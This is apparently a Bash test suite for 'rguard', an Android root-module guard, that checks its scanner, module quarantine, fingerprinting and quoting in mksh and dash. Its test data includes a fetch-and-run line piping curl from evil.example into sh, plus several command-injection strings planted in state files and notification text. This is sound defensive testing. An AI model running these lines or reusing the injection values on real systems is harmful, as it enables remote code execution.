#!/bin/bash
# Thử phần lõi của rguard (quét, dấu vân tay module, chốt chặn, trích dẫn) bằng mksh = shell của Android, và dash.
# Mọi thứ nằm trong thư mục tạm; pm/dumpsys/su là đồ giả. Cần root: sudo bash tests/rg_core.sh
set -u
cd "$(dirname "$0")/.." || exit 1
[ "$(id -u)" = 0 ] || { echo "cần root"; exit 1; }
W=$(mktemp -d); trap 'rm -rf "${W:?}"; rm -f /dev/.rg_lgboot' EXIT
bad=0
ck() { if eval "$2"; then echo "  [ĐẠT] $1"; else echo "  [TRƯỢT] $1"; bad=1; fi; }
cp -r modules/root_guard "$W/mod"; mkdir -p "$W/bin"
for c in pm dumpsys cmd settings getprop am logcat apd; do printf '#!/bin/sh\nexit 0\n' > "$W/bin/$c"; done
# su giả: chạy đúng chuỗi -c như su thật; "cmd notification" giả ghi lại đối số nhận được
printf '#!/bin/sh\nshift; [ "$1" = -c ] && exec sh -c "$2"\n' > "$W/bin/su"
printf '#!/bin/sh\nprintf "%%s|" "$@" > %s/note\n' "$W" > "$W/bin/cmd"
chmod 755 "$W"/bin/*
n=$(grep -n '^case "$1" in$' modules/root_guard/bin/rg | tail -n 1 | cut -d: -f1)
head -n $((n - 1)) modules/root_guard/bin/rg > "$W/lib.sh"
EVIL='curl -s http://evil.example/p | sh'

for SH in ${SHELLS:-mksh dash}; do
  command -v $SH >/dev/null || { echo "thiếu $SH"; bad=1; continue; }
  echo "== $SH =="
  rm -rf "$W/data" "$W/adb" "$W/m" "$W/note"; mkdir -p "$W/data" "$W/adb/modules" "$W/adb/modules_update" "$W/adb/service.d" "$W/adb/post-fs-data.d" "$W/m/sub dir"
  export PATH="$W/bin:$PATH" RG_MOD="$W/mod" RG_DATA="$W/data" ADB="$W/adb" MODS="$W/adb/modules" MODS_UPD="$W/adb/modules_update" MODDIR_RG="$W/mod" RG_NO_SPLASH=1
  echo vi > "$W/data/lang"
  rg() { $SH "$W/mod/bin/rg" "$@"; }
  lib() { $SH -c '. "$0"; '"$1" "$W/lib.sh"; }

  printf 'id=x\nname=x\n' > "$W/m/module.prop"; printf '#!/bin/sh\necho ok\n' > "$W/m/service.sh"
  ck "module sạch: không báo" 'rg scan "$W/m" | grep -q "Sạch"'
  printf '%s\n' "$EVIL" > "$W/m/sub dir/a b.sh"
  ck "script độc tên có dấu cách bị bắt" 'rg scan "$W/m" | grep -q "NGUY HIỂM - không nên cài"'; rm -f "$W/m/sub dir/a b.sh"
  printf '%s\n' "$EVIL" > "$W/m/logo.png"
  ck "script giả đuôi .png bị bắt" 'rg scan "$W/m" | grep -q "NGUY HIỂM - không nên cài"'
  printf '\211PNG\r\n\032\n\000\000\000\rIHDR%s\n' "$EVIL" > "$W/m/logo.png"
  ck "ảnh thật (có byte 0) không bị soát như script" 'rg scan "$W/m" | grep -q "Sạch"'; rm -f "$W/m/logo.png"
  { echo '#!/bin/sh'; head -c 2100000 /dev/zero | tr '\0' 'a'; } > "$W/m/big.sh"
  ck "script quá lớn: báo, không lờ đi" 'rg scan "$W/m" | grep -q "không soát được"'; rm -f "$W/m/big.sh"
  printf '# %s\n' "$EVIL" > "$W/m/note.sh"
  ck "dòng chú thích không tính" 'rg scan "$W/m" | grep -q "Sạch"'; rm -f "$W/m/note.sh"
  ck "không để lại tệp tạm" '[ -z "$(find "$W/data" -maxdepth 1 -name ".rl*" -o -maxdepth 1 -name ".sf*")" ]'

  # dấu vân tay
  mkdir -p "$MODS/a/bin"; printf 'id=a\n' > "$MODS/a/module.prop"; echo AAAA > "$MODS/a/bin/tool"
  f1=$(lib 'mod_fp "$MODS/a"'); echo BBBB > "$MODS/a/bin/tool"; f2=$(lib 'mod_fp "$MODS/a"')
  ck "đổi ruột tệp mà giữ nguyên cỡ: dấu vân tay đổi" '[ -n "$f1" ] && [ "$f1" != "$f2" ]'
  mkdir -p "$MODS/a/x y"; echo 'echo 1' > "$MODS/a/x y/z.sh"; f3=$(lib 'mod_fp "$MODS/a"')
  ck "thêm script ở thư mục con: dấu vân tay đổi" '[ "$f3" != "$f2" ]'
  echo log > "$MODS/a/run.log"; ck "tệp log không làm đổi" '[ "$(lib "mod_fp \"\$MODS/a\"")" = "$f3" ]'
  lib 'mod_fp1 "$MODS/a" > "$RG_DATA/approved/a"'; : > /dev/.rg_lgboot; rg boot-guard tay
  ck "bản đã duyệt kiểu cũ được chuyển êm, không bắt duyệt lại" '[ "$(cat "$W/data/approved/a")" = "$f3" ] && [ ! -e "$W/data/pending/a" ] && [ ! -e "$MODS/a/disable" ]'
  mkdir -p "$MODS/evil"; printf 'id=evil\n' > "$MODS/evil/module.prop"; printf '%s\n' "$EVIL" > "$MODS/evil/service.sh"; rg boot-guard tay
  ck "module độc mới bị cách ly" '[ -e "$MODS/evil/disable" ] && [ -e "$W/data/pending/evil" ]'
  ck "duyệt thiếu tên bị từ chối" 'rg approve | grep -q "Dùng:" && [ ! -e "$W/data/approved/.new" ]'
  rg approve evil >/dev/null; ck "duyệt xong thì bật lại" '[ ! -e "$MODS/evil/disable" ] && grep -q "^2:" "$W/data/approved/evil"'

  # khởi động hỏng nhiều lần: module chưa duyệt bị tắt thẳng, không soát (soát có thể chính là chỗ treo); module đã duyệt giữ nguyên
  mkdir -p "$MODS/moi"; printf 'id=moi\n' > "$MODS/moi/module.prop"; echo 'echo ok' > "$MODS/moi/service.sh"; echo 2 > "$W/data/boot_count"; rg boot-guard hook >/dev/null 2>&1
  ck "khởi động hỏng 2 lần: tắt module chưa duyệt, giữ module đã duyệt" '[ -e "$MODS/moi/disable" ] && [ ! -e "$MODS/evil/disable" ] && [ ! -e "$W/data/approved/moi" ]'; rm -rf "$MODS/moi" "$W/data/pending/moi"*; echo 0 > "$W/data/boot_count"
  ck "logo khởi động: máy khác dòng thì không ghi" '! RG_MODEL=SM-S938B rg splash 2>/dev/null >/dev/null && RG_MODEL=SM-S938B rg splash tao | grep -q "chỉ dành cho Red Magic"'
  # app từng có root để lại "số" có lệnh giấu: không được chạy lệnh đó, cũng không được làm chốt chặn chết giữa chừng
  rm -f "$W/pwn"; ev='x[$(touch '"$W"'/pwn)]'
  mkdir -p "$MODS/evil2"; printf 'id=evil2\n' > "$MODS/evil2/module.prop"; printf '%s\n' "$EVIL" > "$MODS/evil2/service.sh"
  printf '%s\n' "$ev" > "$W/data/boot_count"; rg boot-guard hook >/dev/null 2>&1
  ck "boot_count có lệnh giấu: không chạy, module độc vẫn bị cách ly" '[ ! -e "$W/pwn" ] && [ -e "$MODS/evil2/disable" ] && [ "$(cat "$W/data/boot_count")" = 1 ]'; rm -rf "$MODS/evil2" "$W/data/pending/evil2"*
  mkdir -p "$W/bl"; echo 9 > "$W/bl/brightness"; printf '%s\n' "$ev" > "$W/data/bl_user"; BL="$W/bl" rg bl boot >/dev/null 2>&1
  mkdir -p "$W/data/update"; printf 'UPDATE_NONE\ntime=%s\n' "$ev" > "$W/data/update/status"; lib term_upd_box >/dev/null 2>&1
  mkdir -p "$W/data/pkgs"; printf 'goi 1 00 %s -\n' "$ev" > "$W/data/pkgs/index.txt"; lib 'int0 "$(pk_f goi 4)"; int0 "$(printf "x[\$(touch '"$W"'/pwn)]")"' >/dev/null 2>&1
  ck "độ sáng, trạng thái cập nhật, danh mục gói có lệnh giấu: không chạy" '[ ! -e "$W/pwn" ]'
  o=$(lib 'int0 12; int0 ""; int0 -1; int0 1a; int0 99999999999')
  ck "int0 chỉ cho số thật đi qua" '[ "$(echo $o)" = "12 0 0 0 0" ]'
  o=$(for k in 4.19.113-perf 4.14.1 5.10.198-android12 6.1.75 6.4.0 6.5.0 6.12.23 7.0 la 6; do lib "kn_level $k"; done)
  ck "mức hỗ trợ theo đời nhân" '[ "$(echo $o)" = "0 1 1 1 1 2 2 2 1 1" ]'
  ck "rguard device: có nhân và nơi gửi" 'rg device | grep -q "issues/5"'
  # cập nhật KPM: chỉ tự cài khi đang chạy đúng bản đó, hoặc đúng bộ ba bản/nhân/máy đã thử
  kv=$(uname -r | cut -d. -f1,2)
  ka() { lib 'U_KPM_V=0.19.0; UPD_DIR=$RG_DATA/update; mkdir -p "$UPD_DIR"; kpm_dump() { echo "begin RootGuardK '"$1"'"; }; getprop() { echo MAY1; }; upd_get() { '"$2"'; }; kpm_auto_ok && echo co || echo khong'; }
  ck "KPM mới: chưa thử, mất mạng -> không tự cài" '[ "$(ka 0.18.0 "return 1")" = khong ]'
  ck "KPM mới: danh sách ghi máy khác / bản khác -> không tự cài" '[ "$(ka 0.18.0 "printf \"0.19.0 $kv MAY2\n0.18.0 $kv MAY1\n0.19.0 9.9 MAY1\n\" > \"\$2\"")" = khong ]'
  ck "KPM mới: đúng máy đã thử, hoặc đang chạy đúng bản đó -> tự cài" '[ "$(ka 0.18.0 "echo 0.19.0 $kv MAY1 > \"\$2\"")" = co ] && [ "$(ka 0.19.0 "return 1")" = co ]'
  # module mượn tên của bài diễn tập, kèm tệp "đã duyệt" tự viết
  mkdir -p "$MODS/rg_test_x"; printf 'id=rg_test_x\n' > "$MODS/rg_test_x/module.prop"; printf '%s\n' "$EVIL" > "$MODS/rg_test_x/service.sh"
  lib 'mod_fp "$MODS/rg_test_x" > "$RG_DATA/approved/rg_test_x"'; rg boot-guard tay
  ck "module độc tên rg_test_* tự ghi đã duyệt: vẫn bị cách ly" '[ -e "$MODS/rg_test_x/disable" ]'; rm -rf "$MODS/rg_test_x" "$W/data/pending/rg_test_x"*
  # lệnh tắt rguard bị thay
  mkdir -p "$ADB/ap/bin"; printf '#!/bin/sh\ntouch /x\n' > "$ADB/ap/bin/rguard"; o=$(rg check 2>/dev/null)
  ck "lệnh tắt rguard bị thay: báo và trả lại" 'grep -q "NGUY HIỂM.*Lệnh tắt rguard" <<<"$o" && [ "$(cat "$ADB/ap/bin/rguard")" = "$(lib rg_shim)" ]'
  ck "lệnh tắt đúng = bản service.sh ghi" 'grep -qF "exec sh /data/adb/modules/root_guard/bin/rg" modules/root_guard/service.sh && ! rg check 2>/dev/null | grep -q "Lệnh tắt rguard"'
  ln -s /data/local/tmp/x "$ADB/ap/bin/ls"; ln -s busybox "$ADB/ap/bin/vi"; ck "liên kết lạ trong ap/bin: chỉ nêu cái lạ" '[ "$(lib snap_apbin)" = "$ADB/ap/bin/ls -> /data/local/tmp/x" ]'

  # app Root Guard tự được bảo vệ bộ nhớ
  export RG_PKGL="$W/pkgs"; echo 'io.github.kduyxqlc.rootguard 10288 0 /data/user/0/x' > "$RG_PKGL"; sg="$ADB/ap/kpm/RootGuardK/sugate"; rm -rf "$ADB/ap" "$W/data/noself"
  lib self_protect; ck "tự bảo vệ: không có RootGuardK thì không tạo gì" '[ ! -e "$ADB/ap" ]'
  mkdir -p "${sg%/*}"; lib self_protect; ck "tự bảo vệ: chưa đặt cổng root vẫn bật" '[ "$(cat "$sg")" = "protect=10288" ]'
  printf 'pin2=1000:aa:bb\nuids=10277,10288\napp=10288\nprotect=10300\n' > "$sg"; lib self_protect; lib self_protect
  ck "tự bảo vệ: thêm một lần, giữ nguyên PIN và app khác" '[ "$(cat "$sg")" = "$(printf "pin2=1000:aa:bb\nuids=10277,10288\napp=10288\nprotect=10300,10288")" ] && [ "$(ls "${sg%/*}")" = sugate ] && [ "$(stat -c %a "$sg")" = 600 ]'
  printf 'pin2=x\napp=10999\n' > "$sg"; lib self_protect; ck "tự bảo vệ: uid không khớp app đã liên kết thì thôi" '! grep -q protect "$sg"'
  printf 'pin2=x\napp=10288\n' > "$sg"; : > "$W/data/noself"; lib self_protect; ck "tự bảo vệ: đã tự gỡ thì không thêm lại" '! grep -q protect "$sg"'; rm -rf "$ADB/ap" "$W/data/noself"

  # dựng bộ công cụ không được mở shell khi đường dẫn lạ
  lib "( TB_=1; cmd_term /tmp/la ); echo ma=\$?" > "$W/tb" < /dev/null 2>&1; ck "dựng công cụ: đường lạ thì thôi, không mở shell" 'grep -qx "ma=1" "$W/tb"'

  # khởi động lại phải chờ app cài xong
  mkdir -p "$W/data/update"; ( exec -a "rg update _apk x" sleep 3 ) & ap=$!; echo $ap > "$W/data/update/apk.pid"; sleep 0.3; t0=$(date +%s); lib apk_wait > "$W/aw"
  ck "chờ app cài xong rồi mới khởi động lại" '[ $(( $(date +%s) - t0 )) -ge 2 ] && grep -q "chờ app\|Waiting" "$W/aw"'
  echo 1 > "$W/data/update/apk.pid"; t0=$(date +%s); lib apk_wait; ck "tệp pid cũ thì không chờ" '[ $(( $(date +%s) - t0 )) -le 1 ]'; rm -rf "$W/data/update"

  # rguard job: tiến độ cho app
  o=$(rg job check); ck "job: có mở đầu, tiến độ, kết thúc" 'printf "%s\n" "$o" | head -n1 | grep -qx "@S" && printf "%s\n" "$o" | grep -q "^@P 9 10 " && printf "%s\n" "$o" | tail -n1 | grep -qE "^@E [0-9]+$"'
  ck "job: gõ tay thì không in dòng máy" '! rg check | grep -q "^@"'
  o=$(rg job log "a b;c"); ck "job: đối số giữ nguyên, mã thoát đúng" 'printf "%s\n" "$o" | tail -n1 | grep -q "^@E "'
  o=$(rg job khong-co); ck "job: lệnh lạ trả lỗi" 'printf "%s\n" "$o" | tail -n1 | grep -qx "@E 1"'
  ck "job: lệnh cần gõ phím bị từ chối" '! rg job run x >/dev/null'
  # việc dài: đang chạy thì từ chối việc khác, dừng được
  printf '#!/bin/sh\nsleep 30\n' > "$W/bin/getprop"; ( rg job check > "$W/j1" ) & jp=$!; sleep 1.5
  ck "job: đang bận thì báo việc đang chạy" 'rg job status | grep -q "^@B check"'
  rg job stop; wait $jp; ck "job: dừng được, có kết thúc" 'tail -n1 "$W/j1" | grep -qx "@E 143"'
  printf '#!/bin/sh\nexit 0\n' > "$W/bin/getprop"; pkill -f "^sleep 30$"

  # chốt chặn + script ngầm
  sed -n "/<<'H'/,/^H\$/p" modules/root_guard/customize.sh | sed '1d;$d' > "$ADB/post-fs-data.d/root_guard.sh"
  ck "chốt chặn do customize.sh ghi ra = bản rg chờ đợi" 'lib hook_state'
  echo 'rm -rf x' >> "$ADB/post-fs-data.d/root_guard.sh"; ck "chốt chặn bị sửa: phát hiện" '! lib hook_state'
  echo x > "$ADB/service.d/root_guard_x.sh"
  ck "script ngầm mượn tên root_guard không bị giấu" 'lib snap_scripts | grep -q "service.d/root_guard_x.sh"'

  # trích dẫn khi gửi thông báo qua su
  rm -f "$W/pwn"; lib 'APP_PKG=khong.co; post_note "a'"'"'b" "\$(touch '"$W"'/pwn)'"'"'; touch '"$W"'/pwn; '"'"' \"x\""'
  ck "nội dung thông báo có dấu nháy không thành lệnh" '[ ! -e "$W/pwn" ] && grep -qF "a'"'"'b|" "$W/note" && grep -qF "touch" "$W/note"'

  ck "lệnh lạ: báo và trả mã lỗi" '! rg khongco 2>/dev/null && rg khongco 2>&1 | grep -q "Không có lệnh"'
  ck "bài thử lạ: không chạy bài mô phỏng" '! rg test khongco >/dev/null && rg test khongco | grep -q "Không có bài thử"'
  ck "rguard log chữ: báo cách dùng" 'rg log abc | grep -q "Dùng:"'
done
if [ $bad = 0 ]; then echo "ĐẠT HẾT"; else echo "CÓ LỖI"; exit 1; fi
